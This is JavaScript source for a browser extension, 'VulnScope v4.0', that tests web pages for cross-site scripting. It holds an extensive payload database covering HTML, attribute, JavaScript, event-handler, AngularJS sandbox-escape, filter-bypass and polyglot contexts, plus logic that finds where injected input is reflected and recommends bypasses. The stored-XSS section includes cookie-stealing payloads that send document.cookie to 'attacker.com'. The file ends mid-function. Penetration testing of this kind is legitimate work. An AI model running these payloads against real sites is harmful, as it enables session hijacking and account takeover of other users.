// VulnScope v4.0 - Professional XSS Analyzer
// Complete XSS Testing Suite with Snapshot, URL Scanning, Response Interpretation

// ============ STATE ============
const state = {
  targetTabId: null,
  targetUrl: '',
  beforeSnapshot: null,
  afterSnapshot: null,
  testMarker: 'VULNTEST' + Math.random().toString(36).substring(2, 8).toUpperCase(),
  findings: [],
  customPayloads: [],
  consoleExpanded: true
};

// ============ PAYLOAD DATABASE ============
const PAYLOADS = {
  html: {
    name: 'HTML Context',
    description: 'When input is reflected directly in HTML body',
    payloads: [
      '<script>alert(1)</script>',
      '<script>alert(document.domain)</script>',
      '<img src=x onerror=alert(1)>',
      '<svg onload=alert(1)>',
      '<svg/onload=alert(1)>',
      '<body onload=alert(1)>',
      '<input onfocus=alert(1) autofocus>',
      '<select autofocus onfocus=alert(1)>',
      '<textarea autofocus onfocus=alert(1)>',
      '<video><source onerror=alert(1)>',
      '<video src=x onerror=alert(1)>',
      '<audio src=x onerror=alert(1)>',
      '<marquee onstart=alert(1)>',
      '<details open ontoggle=alert(1)>',
      '<object data="javascript:alert(1)">',
      '<embed src="javascript:alert(1)">',
      '<iframe src="javascript:alert(1)">',
      '<iframe srcdoc="<script>alert(1)</script>">',
      '<math><brute href="javascript:alert(1)">click',
      '<form><button formaction="javascript:alert(1)">X</button>',
      '<xss id=x tabindex=1 onfocus=alert(1)></xss>'
    ]
  },
  
  attr: {
    name: 'Attribute Context',
    description: 'When input is inside an HTML attribute',
    payloads: [
      '" onclick="alert(1)"',
      "' onclick='alert(1)'",
      '" onmouseover="alert(1)" x="',
      "' onmouseover='alert(1)' x='",
      '" onfocus="alert(1)" autofocus x="',
      "' onfocus='alert(1)' autofocus x='",
      '"><script>alert(1)</script>',
      "'><script>alert(1)</script>",
      '"><img src=x onerror=alert(1)>',
      "'><img src=x onerror=alert(1)>",
      '"><svg onload=alert(1)>',
      '" accesskey="x" onclick="alert(1)" x="',
      "' accesskey='x' onclick='alert(1)' x='",
      '"><details open ontoggle=alert(1)>',
      '" autofocus onfocus=alert(1) x="'
    ]
  },
  
  js: {
    name: 'JavaScript Context',
    description: 'When input is inside JavaScript code',
    payloads: [
      "'-alert(1)-'",
      "';alert(1);//",
      "'+alert(1)+'",
      "'-alert(1)//",
      "\\';alert(1);//",
      '"-alert(1)-"',
      '";alert(1);//',
      '"+alert(1)+"',
      '"-alert(1)//',
      '\\";alert(1);//',
      '${alert(1)}',
      '`-alert(1)-`',
      '${alert(document.domain)}',
      '</script><script>alert(1)</script>',
      '</script><svg onload=alert(1)>',
      '</ScRiPt><ScRiPt>alert(1)</ScRiPt>',
      '\\\\";alert(1);//',
      "\\\\';alert(1);//"
    ]
  },
  
  event: {
    name: 'Event Handler Context',
    description: 'When input is inside onclick, onload, etc.',
    payloads: [
      // Standard breakouts
      "'-alert(1)-'",
      "');alert(1);//",
      "'+alert(1)+'",
      '"-alert(1)-"',
      '");alert(1);//',
      '"+alert(1)+"',
      // HTML ENTITY BYPASS - for escaped quotes!
      "&apos;-alert(1)-&apos;",
      "&#39;-alert(1)-&#39;",
      "&quot;-alert(1)-&quot;",
      "&#34;-alert(1)-&#34;",
      // URL format with entity bypass (for URL fields like Website)
      "http://foo?&apos;-alert(1)-&apos;",
      "https://foo?&apos;-alert(1)-&apos;",
      "http://foo?&#39;-alert(1)-&#39;",
      "https://foo?&#39;-alert(1)-&#39;",
      // With x parameter
      "http://foo?x=&apos;-alert(1)-&apos;",
      "https://x?&apos;-alert(1)-&apos;",
      // Backslash escaped bypass
      "\\'-alert(1)//",
      "\\\\'-alert(1)//",
      // Other
      "');alert(1);('",
      '");alert(1);("'
    ]
  },
  
  event_url: {
    name: 'Event Handler (URL Field)',
    description: 'For fields that require http:// format and reflect in event handlers',
    payloads: [
      "http://foo?&apos;-alert(1)-&apos;",
      "https://foo?&apos;-alert(1)-&apos;",
      "http://x?&apos;-alert(document.domain)-&apos;",
      "http://foo?&#39;-alert(1)-&#39;",
      "https://bar?&#39;-alert(1)-&#39;",
      "http://x?&apos;-alert(document.cookie)-&apos;",
      "http://foo?&apos;)&semi;alert(1)&semi;//",
      "http://x?&apos;-confirm(1)-&apos;",
      "http://x?&apos;-prompt(1)-&apos;",
      "http://x?'-alert(1)-'",
      "http://x?&quot;-alert(1)-&quot;",
      "http://foo?&#x27;-alert(1)-&#x27;"
    ]
  },
  
  angular: {
    name: 'AngularJS Context',
    description: 'AngularJS sandbox escape payloads',
    payloads: [
      '{{constructor.constructor("alert(1)")()}}',
      '{{$on.constructor("alert(1)")()}}',
      '{{$eval.constructor("alert(1)")()}}',
      '{{"a".constructor.prototype.charAt=[].join;$eval("x]alert(1)")}}',
      '{{[].pop.constructor("alert(1)")()}}',
      '{{toString.constructor("alert(1)")()}}',
      "{{$new.constructor('alert(1)')()}}",
      '{{a]constructor.prototype.constructor("alert(1)")()}}',
      '{{[1].reduce(alert)}}',
      '{{[1].map(alert)}}',
      '{{[1].forEach(alert)}}'
    ]
  },
  
  dom: {
    name: 'DOM XSS',
    description: 'Payloads for DOM-based XSS',
    payloads: [
      '<img src=x onerror=alert(1)>',
      '<svg onload=alert(1)>',
      '<iframe src="javascript:alert(1)">',
      'javascript:alert(1)',
      '#<img src=x onerror=alert(1)>',
      '#javascript:alert(1)',
      '?default=<script>alert(1)</script>',
      '?search=<img src=x onerror=alert(1)>',
      'data:text/html,<script>alert(1)</script>',
      '"><script>alert(1)</script>'
    ]
  },
  
  href: {
    name: 'href/src Attribute',
    description: 'For injection into href, src, action attributes',
    payloads: [
      'javascript:alert(1)',
      'javascript:alert(document.domain)',
      'javascript:alert(document.cookie)',
      'data:text/html,<script>alert(1)</script>',
      'data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==',
      'javascript:/*--></title></style></textarea></script><svg/onload=alert(1)>',
      'jAvAsCrIpT:alert(1)',
      'javascript\n:alert(1)',
      'javascript\t:alert(1)',
      ' javascript:alert(1)',
      '\tjavascript:alert(1)'
    ]
  },
  
  filter: {
    name: 'Filter Bypass',
    description: 'Payloads to bypass common filters',
    payloads: [
      '<ScRiPt>alert(1)</ScRiPt>',
      '<IMG SRC=x OnErRoR=alert(1)>',
      '<SVG ONLOAD=alert(1)>',
      '<img src=x onerror=&#97;&#108;&#101;&#114;&#116;(1)>',
      '<img/src=x/onerror=alert(1)>',
      '<svg/onload=alert(1)>',
      '%253Cscript%253Ealert(1)%253C/script%253E',
      '<svg onload=alert`1`>',
      '<img src=x onerror=alert`1`>',
      '<script>alert`1`</script>',
      '<img src=x onerror=eval(atob("YWxlcnQoMSk="))>'
    ]
  },
  
  polyglot: {
    name: 'Polyglots',
    description: 'Work in multiple contexts',
    payloads: [
      "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcLiCk=alert() )//",
      "'-alert(1)-'\"<script>alert(1)</script><img src=x onerror=alert(1)>",
      "'\"-->]]>*/</script></style></title></textarea></xmp></noscript><!--<script>alert(1)//",
      "-->'\"</Script><Html Onclick=confirm(1)//<!--",
      "' onclick=alert(1)//<button ' onclick=alert(1)//> */ alert(1)//",
      "javascript:/*</XMP></STYLE></NOSCRIPT></TITLE></TEXTAREA>\"'-->*/prompt(1)",
      "{{constructor.constructor(\"alert(1)\")()}}<script>alert(1)</script><img src=x onerror=alert(1)>",
      "'\"--></style></script><svg onload=alert(1)>",
      '"><img src=x id=confirm(1) onerror=eval(id)>',
      "'-confirm(1)-'\"<img/src=x onerror=confirm(1)>"
    ]
  },
  
  canonical: {
    name: 'Canonical Link Tag',
    description: 'Payloads for XSS in canonical link tag href attribute (requires user interaction)',
    payloads: [
      // Accesskey-based (most reliable for canonical)
      "'accesskey='x'onclick='alert(1)",
      "%27accesskey=%27x%27onclick=%27alert(1)",
      "?'accesskey='x'onclick='alert(1)",
      "?%27accesskey=%27x%27onclick=%27alert(1)",
      "/'accesskey='x'onclick='alert(1)",
      "/?'accesskey='x'onclick='alert(1)",
      // With different access keys
      "'accesskey='a'onclick='alert(document.domain)",
      "'accesskey='z'onclick='alert(1)",
      // Combined with other params
      "?test=1'accesskey='x'onclick='alert(1)",
      "&'accesskey='x'onclick='alert(1)",
      // Tabindex + autofocus (auto-trigger)
      "'tabindex='1'onfocus='alert(1)'autofocus='",
      "?'tabindex='1'onfocus='alert(1)'autofocus='",
      // Other event handlers
      "'onmouseover='alert(1)",
      "'onfocus='alert(1)",
      // Script injection attempts
      "'><script>alert(1)</script>",
      "?'><script>alert(1)</script>",
      // Style-based
      "'style='animation-name:x'onanimationend='alert(1)"
    ]
  },
  
  stored: {
    name: 'Stored XSS',
    description: 'Payloads specifically for stored XSS scenarios',
    payloads: [
      '<script>alert(document.domain)</script>',
      '<img src=x onerror=alert(document.domain)>',
      '<svg onload=alert(document.domain)>',
      // For URL fields with onclick
      "http://foo?&apos;-alert(1)-&apos;",
      "http://x?&#39;-alert(document.domain)-&#39;",
      // For name/comment fields
      '<script>fetch("https://attacker.com/?c="+document.cookie)</script>',
      '<img src=x onerror=this.src="https://attacker.com/?c="+document.cookie>',
    ]
  },
  
  custom: {
    name: 'Custom Payloads',
    description: 'Your custom payloads',
    payloads: []
  }
};

// Context-specific suggestions for snapshot analysis
const CONTEXT_SUGGESTIONS = {
  html_open: {
    name: 'HTML Context (Tags Allowed)',
    description: 'Angle brackets not encoded - can inject new HTML tags',
    payloadCategories: ['html', 'polyglot'],
    specificPayloads: [
      '<script>alert(1)</script>',
      '<img src=x onerror=alert(1)>',
      '<svg onload=alert(1)>'
    ]
  },
  html_encoded: {
    name: 'HTML Context (Angle Brackets Encoded)',
    description: 'Angle brackets are HTML-encoded - try attribute injection or other contexts',
    payloadCategories: ['attr'],
    specificPayloads: []
  },
  attr_double: {
    name: 'Double-Quoted Attribute',
    description: 'Inside attribute with double quotes',
    payloadCategories: ['attr'],
    specificPayloads: [
      '" onclick="alert(1)"',
      '" onmouseover="alert(1)" x="',
      '"><script>alert(1)</script>'
    ]
  },
  attr_single: {
    name: 'Single-Quoted Attribute',
    description: 'Inside attribute with single quotes',
    payloadCategories: ['attr'],
    specificPayloads: [
      "' onclick='alert(1)'",
      "' onmouseover='alert(1)' x='",
      "'><script>alert(1)</script>"
    ]
  },
  attr_href: {
    name: 'href/src Attribute',
    description: 'Inside href or src attribute - try javascript: protocol',
    payloadCategories: ['href', 'dom'],
    specificPayloads: [
      'javascript:alert(1)',
      'javascript:alert(document.domain)'
    ]
  },
  event_single: {
    name: 'Event Handler (Single Quotes)',
    description: 'Inside onclick/onload with single quotes - NOT escaped',
    payloadCategories: ['event'],
    specificPayloads: [
      "'-alert(1)-'",
      "');alert(1);//",
      "'+alert(1)+'"
    ]
  },
  event_double: {
    name: 'Event Handler (Double Quotes)',
    description: 'Inside onclick/onload with double quotes - NOT escaped',
    payloadCategories: ['event'],
    specificPayloads: [
      '"-alert(1)-"',
      '");alert(1);//',
      '"+alert(1)+"'
    ]
  },
  event_escaped: {
    name: 'Event Handler (Quotes ESCAPED with Backslash)',
    description: 'Quotes are backslash-escaped - USE HTML ENTITIES to bypass!',
    payloadCategories: ['event', 'event_url'],
    specificPayloads: [
      "&apos;-alert(1)-&apos;",
      "&#39;-alert(1)-&#39;",
      "http://foo?&apos;-alert(1)-&apos;",
      "https://x?&apos;-alert(1)-&apos;",
      "http://foo?&#39;-alert(1)-&#39;"
    ]
  },
  event_url_escaped: {
    name: 'Event Handler in URL Field (Quotes Escaped)',
    description: 'URL field reflects in onclick with escaped quotes - USE HTML ENTITIES!',
    payloadCategories: ['event_url'],
    specificPayloads: [
      "http://foo?&apos;-alert(1)-&apos;",
      "https://x?&apos;-alert(1)-&apos;",
      "http://foo?&#39;-alert(1)-&#39;",
      "https://bar?&#39;-alert(document.domain)-&#39;",
      "http://x?&apos;-alert(document.cookie)-&apos;"
    ]
  },
  js_single: {
    name: 'JavaScript String (Single Quote)',
    description: 'Inside JS string with single quotes',
    payloadCategories: ['js'],
    specificPayloads: [
      "'-alert(1)-'",
      "';alert(1);//",
      "\\';alert(1);//",
      "</script><script>alert(1)</script>"
    ]
  },
  js_double: {
    name: 'JavaScript String (Double Quote)',
    description: 'Inside JS string with double quotes',
    payloadCategories: ['js'],
    specificPayloads: [
      '"-alert(1)-"',
      '";alert(1);//',
      '\\";alert(1);//',
      '</script><script>alert(1)</script>'
    ]
  },
  js_template: {
    name: 'JavaScript Template Literal',
    description: 'Inside backtick template string',
    payloadCategories: ['js'],
    specificPayloads: ['${alert(1)}', '${alert(document.domain)}', '`-alert(1)-`']
  },
  js_escaped: {
    name: 'JavaScript String (Quotes Escaped)',
    description: 'Quotes escaped with backslash - try breaking out of script tag',
    payloadCategories: ['js'],
    specificPayloads: ['</script><script>alert(1)</script>', '</script><svg onload=alert(1)>']
  },
  angular: {
    name: 'AngularJS Template',
    description: 'AngularJS expression context',
    payloadCategories: ['angular'],
    specificPayloads: [
      '{{constructor.constructor("alert(1)")()}}',
      '{{$on.constructor("alert(1)")()}}'
    ]
  },
  canonical: {
    name: 'Canonical Link Tag',
    description: 'Input reflects in <link rel="canonical"> href attribute',
    payloadCategories: ['canonical'],
    specificPayloads: [
      "?'accesskey='x'onclick='alert(1)",
      "?%27accesskey=%27x%27onclick=%27alert(1)",
      "/?'accesskey='x'onclick='alert(1)",
      "?a=1'accesskey='x'onclick='alert(1)"
    ]
  }
};

// ============ INITIALIZATION ============
document.addEventListener('DOMContentLoaded', () => {
  initializeApp();
  setupEventListeners();
  loadState();
});

function initializeApp() {
  const params = new URLSearchParams(window.location.search);
  state.targetTabId = parseInt(params.get('tabId'));
  state.targetUrl = decodeURIComponent(params.get('url') || '');
  
  document.getElementById('targetUrl').textContent = state.targetUrl || 'No target';
  document.getElementById('targetUrl').title = state.targetUrl;
  document.getElementById('scanUrl').value = state.targetUrl;
  document.getElementById('testMarker').value = state.testMarker;
  
  parseUrlParams(state.targetUrl);
  renderPayloads('all');
  
  log('info', 'VulnScope v4.0 initialized');
  log('info', `Target: ${state.targetUrl}`);
  log('info', `Test Marker: ${state.testMarker}`);
  log('warning', 'For URL fields (Website), use format: http://' + state.testMarker + '.com');
}

function setupEventListeners() {
  // Navigation tabs
  document.querySelectorAll('.nav-tab').forEach(tab => {
    tab.addEventListener('click', () => switchSection(tab.dataset.section));
  });
  
  // Content tabs
  document.querySelectorAll('.content-tab').forEach(tab => {
    tab.addEventListener('click', () => switchContentTab(tab));
  });
  
  // Snapshot workflow
  document.getElementById('takeBeforeBtn').addEventListener('click', takeBeforeSnapshot);
  document.getElementById('takeAfterBtn').addEventListener('click', takeAfterSnapshot);
  document.getElementById('analyzeBtn').addEventListener('click', analyzeSnapshots);
  document.getElementById('resetSnapshotBtn').addEventListener('click', resetSnapshots);
  document.getElementById('autoFillBtn').addEventListener('click', autoFillForms);
  document.getElementById('testMarker').addEventListener('change', e => {
    state.testMarker = e.target.value;
    log('info', `Test marker updated to: ${state.testMarker}`);
  });
  
  // URL Scanner
  document.getElementById('startUrlScanBtn').addEventListener('click', startUrlScan);
  document.getElementById('clearUrlResultsBtn').addEventListener('click', clearUrlResults);
  document.getElementById('scanUrl').addEventListener('input', e => parseUrlParams(e.target.value));
  
  // Payload category selector for URL scanning
  document.querySelectorAll('#urlPayloadSelector .cat-btn').forEach(btn => {
    btn.addEventListener('click', () => {
      btn.classList.toggle('selected');
      updateSelectedPayloadCount();
    });
  });
  
  document.getElementById('selectAllPayloadsBtn').addEventListener('click', () => {
    document.querySelectorAll('#urlPayloadSelector .cat-btn').forEach(btn => btn.classList.add('selected'));
    updateSelectedPayloadCount();
  });
  
  document.getElementById('deselectAllPayloadsBtn').addEventListener('click', () => {
    document.querySelectorAll('#urlPayloadSelector .cat-btn').forEach(btn => btn.classList.remove('selected'));
    updateSelectedPayloadCount();
  });
  
  // Initialize payload count
  updateSelectedPayloadCount();
  
  // Response Interpreter
  document.getElementById('interpretBtn').addEventListener('click', interpretResponse);
  
  // Payloads
  document.querySelectorAll('.category-btn').forEach(btn => {
    btn.addEventListener('click', () => {
      document.querySelectorAll('.category-btn').forEach(b => b.classList.remove('active'));
      btn.classList.add('active');
      renderPayloads(btn.dataset.category);
    });
  });
  document.getElementById('addCustomPayloadBtn').addEventListener('click', addCustomPayloads);
  document.getElementById('clearCustomPayloadsBtn').addEventListener('click', clearCustomPayloads);
  document.getElementById('customPayloadInput').addEventListener('input', updateLineCount);
  document.getElementById('payloadSearch').addEventListener('input', e => searchPayloads(e.target.value));
  document.getElementById('exportPayloadsBtn').addEventListener('click', exportPayloads);
  document.getElementById('importPayloadsBtn').addEventListener('click', importPayloads);
  
  // Findings
  document.getElementById('findingsFilter').addEventListener('change', filterFindings);
  document.getElementById('exportFindingsBtn').addEventListener('click', exportFindings);
  document.getElementById('clearFindingsBtn').addEventListener('click', clearFindings);
  
  // Console
  document.getElementById('consoleToggle').addEventListener('click', toggleConsole);
  document.getElementById('clearConsoleBtn').addEventListener('click', clearConsole);
  
  // Refresh target
  document.getElementById('refreshTargetBtn').addEventListener('click', refreshTarget);
}

// ============ NAVIGATION ============
function switchSection(sectionName) {
  document.querySelectorAll('.nav-tab').forEach(t => t.classList.remove('active'));
  document.querySelectorAll('.section').forEach(s => s.classList.remove('active'));
  
  document.querySelector(`[data-section="${sectionName}"]`).classList.add('active');
  document.getElementById(`${sectionName}-section`).classList.add('active');
}

function switchContentTab(tab) {
  const panel = tab.closest('.main-content');
  panel.querySelectorAll('.content-tab').forEach(t => t.classList.remove('active'));
  panel.querySelectorAll('.tab-panel').forEach(p => p.classList.remove('active'));
  
  tab.classList.add('active');
  document.getElementById(`${tab.dataset.tab}-panel`).classList.add('active');
}

// ============ SNAPSHOT ANALYZER ============
async function takeBeforeSnapshot() {
  if (!state.targetTabId) {
    log('error', 'No target tab. Open this from the extension popup on a target page.');
    return;
  }
  
  log('info', 'Taking BEFORE snapshot...');
  
  try {
    const response = await chrome.tabs.sendMessage(state.targetTabId, { action: 'CAPTURE_SNAPSHOT' });
    
    if (response && response.html) {
      state.beforeSnapshot = {
        html: response.html,
        url: response.url,
        timestamp: Date.now()
      };
      
      updateStatus('beforeStatus', true, `Captured (${formatBytes(response.html.length)})`);
      document.getElementById('takeAfterBtn').disabled = false;
      document.getElementById('beforeRaw').textContent = response.html;
      
      log('success', '✓ BEFORE snapshot captured successfully!');
      log('info', '');
      log('info', '=== NEXT STEPS ===');
      log('info', `1. Fill the form fields with marker: ${state.testMarker}`);
      log('warning', `   For URL/Website fields, use: http://${state.testMarker}.com`);
      log('warning', `   For Email fields, use: ${state.testMarker}@test.com`);
      log('info', '2. Submit the form');
      log('info', '3. Wait for the page to load with your data');
      log('info', '4. Click "Take AFTER Snapshot"');
    } else {
      log('error', 'Failed to capture snapshot: ' + (response?.error || 'Unknown error'));
    }
  } catch (e) {
    log('error', `Snapshot error: ${e.message}`);
    log('warning', 'Make sure you opened this from the extension popup on the target page');
  }
}

async function takeAfterSnapshot() {
  if (!state.targetTabId) {
    log('error', 'No target tab');
    return;
  }
  
  log('info', 'Taking AFTER snapshot...');
  
  try {
    const response = await chrome.tabs.sendMessage(state.targetTabId, { action: 'CAPTURE_SNAPSHOT' });
    
    if (response && response.html) {
      state.afterSnapshot = {
        html: response.html,
        url: response.url,
        timestamp: Date.now()
      };
      
      updateStatus('afterStatus', true, `Captured (${formatBytes(response.html.length)})`);
      document.getElementById('analyzeBtn').disabled = false;
      document.getElementById('afterRaw').textContent = response.html;
      
      log('success', '✓ AFTER snapshot captured successfully!');
      log('info', '');
      log('info', 'Click "Analyze & Compare" to find where your input was reflected');
    } else {
      log('error', 'Failed to capture snapshot');
    }
  } catch (e) {
    log('error', `Snapshot error: ${e.message}`);
  }
}

function analyzeSnapshots() {
  if (!state.beforeSnapshot || !state.afterSnapshot) {
    log('error', 'Both snapshots required');
    return;
  }
  
  log('info', '');
  log('info', '═══════════════════════════════════════════');
  log('info', '       ANALYZING SNAPSHOTS');
  log('info', '═══════════════════════════════════════════');
  
  const before = state.beforeSnapshot.html;
  const after = state.afterSnapshot.html;
  const marker = state.testMarker;
  
  // Find differences
  const diff = computeDiff(before, after);
  displayDiff(diff);
  
  // Find marker reflections - check multiple variations
  const markersToCheck = [
    marker,
    `http://${marker}.com`,
    `https://${marker}.com`,
    `${marker}@test.com`,
    marker.toLowerCase(),
    marker.toUpperCase()
  ];
  
  let allReflections = [];
  
  for (const m of markersToCheck) {
    if (after.includes(m)) {
      log('success', `Found marker variation: ${m}`);
      const reflections = findReflections(before, after, m);
      allReflections = allReflections.concat(reflections);
    }
  }
  
  // Remove duplicates based on position
  const uniqueReflections = [];
  const seenPositions = new Set();
  for (const r of allReflections) {
    if (!seenPositions.has(r.position)) {
      seenPositions.add(r.position);
      uniqueReflections.push(r);
    }
  }
  
  // Display analysis
  displaySnapshotAnalysis(uniqueReflections);
  
  if (uniqueReflections.length > 0) {
    log('success', `✓ Analysis complete: ${uniqueReflections.length} reflection point(s) found!`);
    
    // Add to findings
    uniqueReflections.forEach(r => {
      addFinding({
        type: 'reflection',
        xssType: detectXSSType(r),
        context: r,
        marker: r.marker,
        severity: calculateSeverity(r),
        url: state.afterSnapshot.url,
        timestamp: Date.now()
      });
    });
  } else {
    log('warning', 'No reflections found. Check if:');
    log('warning', '- You used the correct marker format');
    log('warning', '- The form was submitted successfully');
    log('warning', '- The data appears on this page (might be on a different page)');
  }
}

function findReflections(before, after, marker) {
  const reflections = [];
  
  if (!after.includes(marker)) {
    return reflections;
  }
  
  const wasInBefore = before.includes(marker);
  
  // Find all occurrences
  let pos = 0;
  let index = 0;
  while ((pos = after.indexOf(marker, pos)) !== -1) {
    // Skip if this exact position existed in before (not new)
    const beforePos = before.indexOf(marker);
    const isNew = !wasInBefore || pos !== beforePos;
    
    if (isNew || reflections.length === 0) {
      const context = analyzeReflectionContext(after, pos, marker);
      context.index = ++index;
      context.isNew = isNew;
      context.marker = marker;
      reflections.push(context);
      
      log('info', `Reflection #${index}: ${context.type}${context.subtype ? ' (' + context.subtype + ')' : ''}`);
    }
    pos += marker.length;
  }
  
  return reflections;
}

function analyzeReflectionContext(html, position, marker) {
  const beforeText = html.substring(Math.max(0, position - 300), position);
  const afterText = html.substring(position + marker.length, Math.min(html.length, position + marker.length + 100));
  const snippet = html.substring(Math.max(0, position - 80), Math.min(html.length, position + marker.length + 80));
  
  const context = {
    position,
    marker,
    snippet,
    beforeContext: beforeText,
    afterContext: afterText,
    type: 'html',
    subtype: null,
    tag: null,
    attribute: null,
    encoding: {
      anglesEncoded: false,
      singleQuotesEscaped: false,
      doubleQuotesEscaped: false,
      backslashEscaped: false,
      htmlEntitiesUsed: false
    },
    suggestions: [],
    isUrlField: marker.startsWith('http://') || marker.startsWith('https://')
  };
  
  // Check if inside <script> tag
  const scriptOpenPos = beforeText.lastIndexOf('<script');
  const scriptClosePos = beforeText.lastIndexOf('</script');
  if (scriptOpenPos > scriptClosePos && scriptOpenPos !== -1) {
    context.type = 'javascript';
    analyzeJSContext(context, beforeText, marker);
    return context;
  }
  
  // Check if inside an event handler (onclick, onload, onerror, etc.)
  const eventMatch = beforeText.match(/\s(on\w+)\s*=\s*(['"])?([^'"]*?)$/i);
  if (eventMatch) {
    context.type = 'event_handler';
    context.subtype = eventMatch[1].toLowerCase(); // e.g., 'onclick', 'onload'
    const quote = eventMatch[2] || '';
    const handlerContent = eventMatch[3] || '';
    
    log('info', `  → Found in ${context.subtype} event handler`);
    
    // Check for escaping by looking at the actual content
    // Look for patterns like: tracker.track('VALUE') where VALUE contains our marker
    const fullHandler = handlerContent + marker + afterText.substring(0, 50);
    
    // Detect if quotes are being escaped with backslash
    // Pattern: \' or \" before our marker position
    const hasBackslashEscape = handlerContent.includes("\\'") || 
                               handlerContent.includes('\\"') ||
                               fullHandler.includes("\\'") ||
                               /\\'/.test(snippet) ||
                               /\\"/.test(snippet);
    
    if (hasBackslashEscape) {
      context.encoding.backslashEscaped = true;
      context.encoding.singleQuotesEscaped = true;
      log('warning', '  → QUOTES ARE BACKSLASH-ESCAPED! Use HTML entities: &apos; or &#39;');
      
      if (context.isUrlField) {
        context.suggestions.push('event_url_escaped');
      } else {
        context.suggestions.push('event_escaped');
      }
    } else if (quote === "'") {
      context.suggestions.push('event_single');
      log('info', '  → Single quote context (not escaped)');
    } else if (quote === '"') {
      context.suggestions.push('event_double');
      log('info', '  → Double quote context (not escaped)');
    } else {
      context.suggestions.push('event_escaped');
    }
    
    return context;
  }
  
  // Check if inside an attribute
  const attrMatch = beforeText.match(/<(\w+)[^>]*?\s(\w+)\s*=\s*(['"]?)([^'">]*)$/i);
  if (attrMatch) {
    const tag = attrMatch[1].toLowerCase();
    const attr = attrMatch[2].toLowerCase();
    const quote = attrMatch[3];
    
    context.type = 'attribute';
    context.subtype = attr;
    context.tag = tag;
    context.attribute = attr;
    
    log('info', `  → Found in <${tag}> ${attr} attribute`);
    
    if (attr === 'href' || attr === 'src' || attr === 'action' || attr === 'data') {
      context.suggestions.push('attr_href');
    } else if (quote === '"') {
      context.suggestions.push('attr_double');
    } else if (quote === "'") {
      context.suggestions.push('attr_single');
    }
    return context;
  }
  
  // Check for AngularJS
  if (html.includes('ng-app') || beforeText.includes('{{') || afterText.includes('}}')) {
    const angularMatch = beforeText.match(/\{\{[^}]*$/);
    if (angularMatch) {
      context.type = 'angular';
      context.suggestions.push('angular');
      log('info', '  → AngularJS template context');
      return context;
    }
  }
  
  // Default: HTML context - check if angle brackets would work
  // Test by looking for encoded versions nearby
  const nearbyContent = html.substring(Math.max(0, position - 200), Math.min(html.length, position + marker.length + 200));
  if (nearbyContent.includes('&lt;') || nearbyContent.includes('&gt;')) {
    context.encoding.anglesEncoded = true;
    context.suggestions.push('html_encoded');
    log('warning', '  → Angle brackets appear to be HTML-encoded');
  } else {
    context.suggestions.push('html_open');
    log('success', '  → HTML context - tags may be injectable!');
  }
  
  return context;
}

function analyzeJSContext(context, before, marker) {
  const last150 = before.slice(-150);
  
  // Check for template literal
  const backtickCount = (last150.match(/`/g) || []).length;
  if (backtickCount % 2 === 1) {
    context.subtype = 'template_literal';
    context.suggestions.push('js_template');
    log('info', '  → JavaScript template literal context');
    return;
  }
  
  // Check for string context
  let inSingleQuote = false;
  let inDoubleQuote = false;
  let escaped = false;
  
  for (let i = 0; i < last150.length; i++) {
    const char = last150[i];
    
    if (escaped) {
      escaped = false;
      continue;
    }
    
    if (char === '\\') {
      escaped = true;
      context.encoding.backslashEscaped = true;
      continue;
    }
    
    if (char === "'" && !inDoubleQuote) {
      inSingleQuote = !inSingleQuote;
    } else if (char === '"' && !inSingleQuote) {
      inDoubleQuote = !inDoubleQuote;
    }
  }
  
  if (inSingleQuote) {
    context.subtype = 'single_quote';
    if (context.encoding.backslashEscaped) {
      context.suggestions.push('js_escaped');
      log('warning', '  → JavaScript single-quoted string with escaping');
    } else {
      context.suggestions.push('js_single');
      log('info', '  → JavaScript single-quoted string');
    }
  } else if (inDoubleQuote) {
    context.subtype = 'double_quote';
    if (context.encoding.backslashEscaped) {
      context.suggestions.push('js_escaped');
      log('warning', '  → JavaScript double-quoted string with escaping');
    } else {
      context.suggestions.push('js_double');
      log('info', '  → JavaScript double-quoted string');
    }
  } else {
    context.subtype = 'code';
    context.suggestions.push('js_escaped');
    log('info', '  → JavaScript code context');
  }
}

function displaySnapshotAnalysis(reflections) {
  const container = document.getElementById('snapshotAnalysis');
  
  if (reflections.length === 0) {
    container.innerHTML = `
      <div class="empty-state warning">
        <div class="empty-icon">⚠️</div>
        <h3>No Reflections Found</h3>
        <p>The marker was not found in the AFTER snapshot.</p>
        <ul class="tips-list">
          <li>Check if you used the marker: <code>${escapeHtml(state.testMarker)}</code></li>
          <li>For URL/Website fields, use: <code>http://${escapeHtml(state.testMarker)}.com</code></li>
          <li>For Email fields, use: <code>${escapeHtml(state.testMarker)}@test.com</code></li>
          <li>Make sure the form was submitted successfully</li>
          <li>The reflection might be on a different page (check the page where your comment/data appears)</li>
        </ul>
      </div>`;
    return;
  }
  
  container.innerHTML = reflections.map(r => `
    <div class="reflection-card">
      <div class="reflection-header">
        <span class="reflection-badge">#${r.index}</span>
        <span class="reflection-type type-${r.type}">${r.type.toUpperCase()}</span>
        ${r.subtype ? `<span class="reflection-subtype">${r.subtype}</span>` : ''}
        ${r.tag ? `<span class="reflection-tag">&lt;${r.tag}&gt;</span>` : ''}
        ${r.attribute ? `<span class="reflection-subtype">${r.attribute}</span>` : ''}
        ${r.isNew ? '<span class="reflection-new">NEW</span>' : ''}
      </div>
      
      <div class="reflection-body">
        <div class="reflection-row">
          <label>Context Analysis:</label>
          <span>${getContextDescription(r)}</span>
        </div>
        
        <div class="reflection-row">
          <label>Encoding/Escaping Detected:</label>
          <div class="encoding-indicators">
            ${r.encoding.anglesEncoded ? '<span class="enc-bad">&lt;&gt; HTML-encoded</span>' : '<span class="enc-good">&lt;&gt; Not encoded</span>'}
            ${r.encoding.backslashEscaped ? '<span class="enc-bad">\\\' Backslash escaping detected!</span>' : ''}
            ${r.encoding.singleQuotesEscaped ? '<span class="enc-bad">\' Quotes escaped</span>' : ''}
            ${r.isUrlField ? '<span class="enc-info">URL field format</span>' : ''}
          </div>
        </div>
        
        <div class="reflection-row">
          <label>HTML Snippet (marker highlighted):</label>
          <pre class="code-snippet">${highlightMarker(escapeHtml(r.snippet), r.marker)}</pre>
        </div>
        
        ${r.encoding.backslashEscaped && (r.type === 'event_handler' || r.type === 'javascript') ? `
          <div class="reflection-row important-note">
            <label>⚠️ IMPORTANT - Bypass Strategy:</label>
            <p>Quotes are escaped with backslash. Use <strong>HTML entities</strong> to bypass!</p>
            <p>The browser decodes HTML entities <em>after</em> the JavaScript escaping happens.</p>
